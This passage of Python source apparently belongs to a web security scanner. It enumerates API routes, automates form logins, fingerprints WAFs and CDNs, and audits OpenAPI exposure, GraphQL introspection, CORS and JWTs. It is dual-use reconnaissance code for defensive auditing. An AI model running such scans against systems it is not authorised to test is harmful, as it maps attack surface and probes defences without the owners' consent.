        if parsed.path in ("", "/", "/api", "/rest"):
            return
        if full not in seen_urls:
            seen_urls.add(full)
            candidate_urls.append(full)

    for r in js_routes:
        _add_candidate(r)
    for spec in specs:
        for p in spec.get("sample_paths") or []:
            _add_candidate(p)
    for r in (extra_routes or []):
        _add_candidate(r)
    for p in _DEFAULT_API_PATHS:
        _add_candidate(p)

    # Measure a soft-404 / SPA-shell fallback baseline before probing candidates.
    baseline = await http_request(f"{root}/kaliai-api-{random.randint(100000, 999999)}", timeout=timeout, cookies=cookies)
    baseline_len = int(baseline.get("body_len") or 0) if baseline.get("status") in (200, 403) else -1
    baseline_head = re.sub(r"\s+", " ", (baseline.get("body") or "")[:1000]).strip().lower()
    baseline_ctype = next((v for k, v in (baseline.get("headers") or {}).items() if k.lower() == "content-type"), "").lower()
    baseline_html = "text/html" in baseline_ctype or "<html" in baseline_head

    points: list[dict[str, Any]] = []
    seen_points: set[tuple[str, str]] = set()
    sem = asyncio.Semaphore(8)

    async def _probe_one(api_url: str) -> dict[str, Any] | None:
        async with sem:
            try:
                res = await _sweep_get(api_url, timeout, cookies)
            except Exception:
                return None
        if _is_spa_fallback(res, baseline_len, baseline_head, baseline_html):
            return None
        return {"url": api_url, "path": urllib.parse.urlparse(api_url).path}

    probed = await asyncio.gather(*[_probe_one(u) for u in candidate_urls[:40]])
    for item in probed:
        if not item:
            continue
        template = _api_json_template(item["path"])
        for field in template:
            key = (item["url"], field)
            if key in seen_points:
                continue
            seen_points.add(key)
            points.append({
                "url": item["url"], "param": field, "method": "POST",
                "form": None, "json": dict(template),
            })
    return points


# ── Authenticated scanning ─────────────────────────────────────────────────

_LOGIN_USER_HINTS = ("user", "username", "email", "login", "account", "uname", "uid")
_LOGIN_FAILURE_MARKERS = (
    "login failed", "invalid credentials", "incorrect username", "wrong password",
    "invalid login", "authentication failed",
)


def parse_cookie_string(raw: str) -> dict[str, str]:
    """Turn a browser Cookie header value ("a=1; b=2") into a session jar."""
    jar: dict[str, str] = {}
    for part in (raw or "").split(";"):
        part = part.strip()
        if not part or "=" not in part:
            continue
        name, _, value = part.partition("=")
        if name.strip():
            jar[name.strip()] = value.strip()
    return jar


async def login_form(
    url: str,
    username: str,
    password: str,
    cookies: dict[str, str] | None = None,
    timeout: float = 8.0,
) -> dict[str, Any]:
    """Log in through the page's own form and return the session cookies.

    Hidden fields such as CSRF tokens are replayed exactly as the page supplied
    them, which is what makes logins to apps like DVWA work. Success is only
    reported when the target issued a new cookie and the response does not say
    the login was rejected.
    """
    page = url if url.startswith(("http://", "https://")) else f"http://{url}"
    jar: dict[str, str] = dict(cookies or {})
    landing = await http_request(page, timeout=timeout, cookies=jar or None)
    if landing["status"] == 0:
        return {"ok": False, "cookies": jar,
                "detail": f"login page unreachable: {landing['error']}"}
    for cookie in _response_cookies(landing):
        jar[cookie["name"]] = cookie["value"]

    action_page = landing.get("final_url") or page
    forms = [
        form for form in parse_forms(landing["body"], action_page)
        if any(field["type"] == "password" for field in form["fields"])
    ]
    if not forms:
        return {"ok": False, "cookies": jar,
                "detail": f"no login form with a password field on {action_page}"}
    form = next((f for f in forms if f["method"] == "POST"), forms[0])

    fields: dict[str, str] = {}
    for field in form["fields"]:
        name, kind = field["name"], field["type"]
        lowered = name.lower()
        if kind == "password":
            fields[name] = password
        elif kind in ("submit", "button", "image"):
            fields[name] = field.get("value") or name
        elif "pass" not in lowered and any(hint in lowered for hint in _LOGIN_USER_HINTS):
            fields[name] = username
        else:
            fields[name] = field.get("value", "")

    before = dict(jar)
    if form["method"] == "POST":
        response = await http_request(
            form["action"], data=fields, timeout=timeout, cookies=jar or None
        )
    else:
        separator = "&" if "?" in form["action"] else "?"
        response = await http_request(
            form["action"] + separator + urllib.parse.urlencode(fields),
            timeout=timeout, cookies=jar or None,
        )
    for cookie in _response_cookies(response):
        jar[cookie["name"]] = cookie["value"]

    body_low = (response["body"] or "").lower()
    rejected = next((marker for marker in _LOGIN_FAILURE_MARKERS if marker in body_low), "")
    issued = sorted(k for k, v in jar.items() if before.get(k) != v)
    if not issued:
        detail = f"login POST returned HTTP {response['status']} but set no cookie"
    elif rejected:
        detail = f"target rejected the login ('{rejected}')"
    else:
        detail = f"logged in, session cookie(s): {', '.join(issued)}"

    return {
        "ok": bool(issued) and not rejected,
        "cookies": jar,
        "detail": detail,
        "status": response["status"],
        "url": form["action"],
        "fields": sorted(fields),
    }


# ── Modern Web / SPA / API Security Posture Audits ──────────────────────────

_WAF_HEADER_SIGNATURES: tuple[tuple[str, str, str], ...] = (
    ("Cloudflare", "cf-ray", ""),
    ("Cloudflare", "server", "cloudflare"),
    ("Akamai", "x-akamai-transformed", ""),
    ("Akamai", "server", "akamaighost"),
    ("Fastly", "x-served-by", "cache-"),
    ("Fastly", "via", "varnish"),
    ("AWS CloudFront", "x-amz-cf-id", ""),
    ("AWS CloudFront", "via", "cloudfront"),
    ("AWS WAF", "x-amzn-waf-action", ""),
    ("Sucuri", "x-sucuri-id", ""),
    ("Sucuri", "server", "sucuri"),
    ("Imperva/Incapsula", "x-iinfo", ""),
    ("Imperva/Incapsula", "x-cdn", "imperva"),
    ("F5 BIG-IP", "server", "bigip"),
    ("ModSecurity", "server", "mod_security"),
    ("Vercel", "x-vercel-id", ""),
    ("Netlify", "x-nf-request-id", ""),
)


def detect_waf(probe: dict[str, Any]) -> list[str]:
    """Identify WAF / CDN edge providers from HTTP response headers."""
    headers = {str(k).lower(): str(v).lower() for k, v in (probe.get("headers") or {}).items()}
    detected: list[str] = []
    for name, header_key, needle in _WAF_HEADER_SIGNATURES:
        if header_key not in headers:
            continue
        if not needle or needle in headers[header_key]:
            if name not in detected:
                detected.append(name)
    return detected


_BLOCK_BODY_MARKERS: tuple[tuple[str, str], ...] = (
    ("cf-chl-", "Cloudflare challenge"),
    ("attention required! | cloudflare", "Cloudflare WAF block"),
    ("access denied", "WAF/Origin Access Denied"),
    ("incapsula incident id", "Imperva/Incapsula block"),
    ("too many requests", "Rate limited"),
    ("request blocked", "WAF request block"),
)


def classify_http_block(response: dict[str, Any]) -> str:
    """Return a short label when a response looks rate-limited, proxied, or WAF-blocked ('' otherwise)."""
    status = int(response.get("status") or 0)
    if status == 429:
        return "rate_limited (HTTP 429)"
    if status in (502, 503, 504):
        return f"proxy_or_gateway_error (HTTP {status})"
    if status in (403, 406, 503):
        body_low = str(response.get("body") or "")[:4000].lower()
        for needle, label in _BLOCK_BODY_MARKERS:
            if needle in body_low:
                return f"waf_block ({label}, HTTP {status})"
        hdrs = {str(k).lower(): str(v).lower() for k, v in (response.get("headers") or {}).items()}
        if "cf-mitigated" in hdrs or "x-amzn-waf-action" in hdrs:
            return f"waf_block (HTTP {status})"
    return ""


_SCRIPT_SRC_RE = re.compile(r'<script[^>]+src=["\']([^"\']+)["\']', re.IGNORECASE)
_JS_API_PATH_RE = re.compile(
    r"""["'`](\/(?:api|v[0-9]+|graphql|rest|auth|oauth|admin|internal)(?:\/[A-Za-z0-9_.\-:{}]+)*\/?)["'`]"""
)


async def extract_js_endpoints(
    root: str,
    html_body: str,
    *,
    max_scripts: int = 8,
    timeout: float = 6.0,
    cookies: dict[str, str] | None = None,
) -> list[str]:
    """Fetch same-origin JS bundles referenced by *html_body* and extract API route strings."""
    base = base_url(root)
    origin_netloc = urllib.parse.urlparse(base).netloc
    script_urls: list[str] = []
    for raw_src in _SCRIPT_SRC_RE.findall(html_body or ""):
        abs_url = urllib.parse.urljoin(base + "/", raw_src.strip())
        parsed = urllib.parse.urlparse(abs_url)
        if parsed.netloc == origin_netloc and abs_url not in script_urls:
            script_urls.append(abs_url)
            if len(script_urls) >= max_scripts:
                break

    routes: list[str] = []
    seen: set[str] = set()
    for path in _JS_API_PATH_RE.findall(html_body or ""):
        if path not in seen:
            seen.add(path)
            routes.append(urllib.parse.urljoin(base + "/", path.lstrip("/")))

    for script_url in script_urls:
        res = await _sweep_get(script_url, timeout=timeout, cookies=cookies)
        if res.get("status") != 200 or not res.get("body"):
            continue
        for path in _JS_API_PATH_RE.findall(res["body"]):
            full = urllib.parse.urljoin(base + "/", path.lstrip("/"))
            if full not in seen:
                seen.add(full)
                routes.append(full)
                if len(routes) >= 50:
                    return routes
    return routes


_OPENAPI_PATHS: tuple[str, ...] = (
    "/openapi.json",
    "/swagger.json",
    "/api/openapi.json",
    "/api/swagger.json",
    "/v3/api-docs",
    "/v2/api-docs",
    "/api-docs",
)


async def check_api_specs(
    root: str,
    *,
    timeout: float = 6.0,
    cookies: dict[str, str] | None = None,
) -> list[dict[str, Any]]:
    """Read-only check for publicly exposed OpenAPI / Swagger JSON specifications."""
    base = base_url(root).rstrip("/")
    found: list[dict[str, Any]] = []
    for path in _OPENAPI_PATHS:
        url = base + path
        res = await _sweep_get(url, timeout=timeout, cookies=cookies)
        if res.get("status") != 200:
            continue
        body = (res.get("body") or "").strip()
        if not body.startswith("{"):
            continue
        try:
            doc = json.loads(body)
        except json.JSONDecodeError:
            continue
        if not isinstance(doc, dict):
            continue
        if "openapi" in doc or "swagger" in doc or ("paths" in doc and isinstance(doc.get("paths"), dict)):
            paths = doc.get("paths") if isinstance(doc.get("paths"), dict) else {}
            found.append({
                "url": url,
                "path": path,
                "spec_version": str(doc.get("openapi") or doc.get("swagger") or "unknown"),
                "endpoint_count": len(paths),
                "sample_paths": list(paths.keys())[:10],
            })
    return found


_GRAPHQL_PATHS: tuple[str, ...] = ("/graphql", "/api/graphql", "/v1/graphql")


async def check_graphql_introspection(
    root: str,
    *,
    timeout: float = 6.0,
    cookies: dict[str, str] | None = None,
) -> list[dict[str, Any]]:
    """Read-only check for whether GraphQL schema introspection is enabled."""
    base = base_url(root).rstrip("/")
    query_body = json.dumps({"query": "{__schema{types{name}}}"}).encode("utf-8")
    extra_headers = {"Content-Type": "application/json"}
    if cookies:
        extra_headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items() if k and v is not None)
    exposed: list[dict[str, Any]] = []
    for path in _GRAPHQL_PATHS:
        url = base + path
        res = await asyncio.to_thread(
            _http_blocking, url, "POST", extra_headers, timeout, 1, SWEEP_BODY_LIMIT, query_body
        )
        if res.get("status") != 200:
            continue
        body = res.get("body") or ""
        if "__schema" not in body:
            continue
        try:
            data = json.loads(body)
            types = data.get("data", {}).get("__schema", {}).get("types", [])
        except Exception:
            continue
        if isinstance(types, list) and types:
            exposed.append({
                "url": url,
                "path": path,
                "type_count": len(types),
            })
    return exposed


async def audit_cors(
    url: str,
    *,
    timeout: float = 6.0,
    cookies: dict[str, str] | None = None,
) -> dict[str, Any] | None:
    """Check whether CORS dangerously reflects an untrusted Origin header."""
    probe_origin = "https://cors-audit.invalid"
    res = await http_request(
        url,
        headers={"Origin": probe_origin},
        timeout=timeout,
        cookies=cookies,
    )
    if res.get("status") == 0:
        return None
    hdrs = {str(k).lower(): str(v) for k, v in (res.get("headers") or {}).items()}
    acao = hdrs.get("access-control-allow-origin", "").strip()
    acac = hdrs.get("access-control-allow-credentials", "").strip().lower() == "true"
    if not acao:
        return None
    reflected = acao.lower() == probe_origin
    if reflected and acac:
        return {
            "url": url,
            "severity": "high",
            "issue": "CORS reflects arbitrary Origin with Access-Control-Allow-Credentials: true",
            "acao": acao,
            "acac": True,
        }
    if reflected:
        return {
            "url": url,
            "severity": "medium",
            "issue": "CORS reflects arbitrary Origin header",
            "acao": acao,
            "acac": False,
        }
    if acao == "*" and acac:
        return {
            "url": url,
            "severity": "medium",
            "issue": "CORS combines wildcard '*' with Access-Control-Allow-Credentials: true",
            "acao": acao,
            "acac": True,
        }
    return None


_JWT_TOKEN_RE = re.compile(r"\beyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]*")


def _b64url_json(segment: str) -> dict[str, Any] | None:
    import base64
    padded = segment + "=" * (-len(segment) % 4)
    try:
        raw = base64.urlsafe_b64decode(padded)
        obj = json.loads(raw.decode("utf-8"))
        return obj if isinstance(obj, dict) else None
    except Exception:
        return None


def audit_jwt_tokens(headers: dict[str, str] | None = None, cookies: dict[str, str] | None = None) -> list[dict[str, Any]]:
    """Passively inspect JWT structures in headers/cookies without exposing full tokens."""
    sources: list[tuple[str, str]] = []
    for k, v in (headers or {}).items():
        sources.append((f"header:{k}", str(v)))
    for k, v in (cookies or {}).items():
        sources.append((f"cookie:{k}", str(v)))

    findings: list[dict[str, Any]] = []
    seen_prefix: set[str] = set()
    now = time.time()
    for src, text in sources:
        for token in _JWT_TOKEN_RE.findall(text):
            prefix = token[:20]
            if prefix in seen_prefix:
                continue
            parts = token.split(".")
            if len(parts) != 3:
                continue
            hdr = _b64url_json(parts[0])
            payload = _b64url_json(parts[1])
            if not hdr or not payload:
                continue
            seen_prefix.add(prefix)
            alg = str(hdr.get("alg") or "")
            issues: list[str] = []
            severity = "low"
            if alg.lower() == "none":
                issues.append("JWT uses alg='none' (unsigned token)")
                severity = "high"
            if "exp" not in payload:
                issues.append("JWT has no 'exp' expiration claim")
                if severity == "low":
                    severity = "medium"
            elif isinstance(payload.get("exp"), (int, float)) and payload["exp"] < now:
                issues.append("JWT expiration ('exp') is already in the past")
            if issues:
                findings.append({
                    "source": src,
                    "alg": alg,
                    "severity": severity,
                    "issues": issues,
                    "token_preview": f"{prefix}...[redacted]",
                })
    return findings
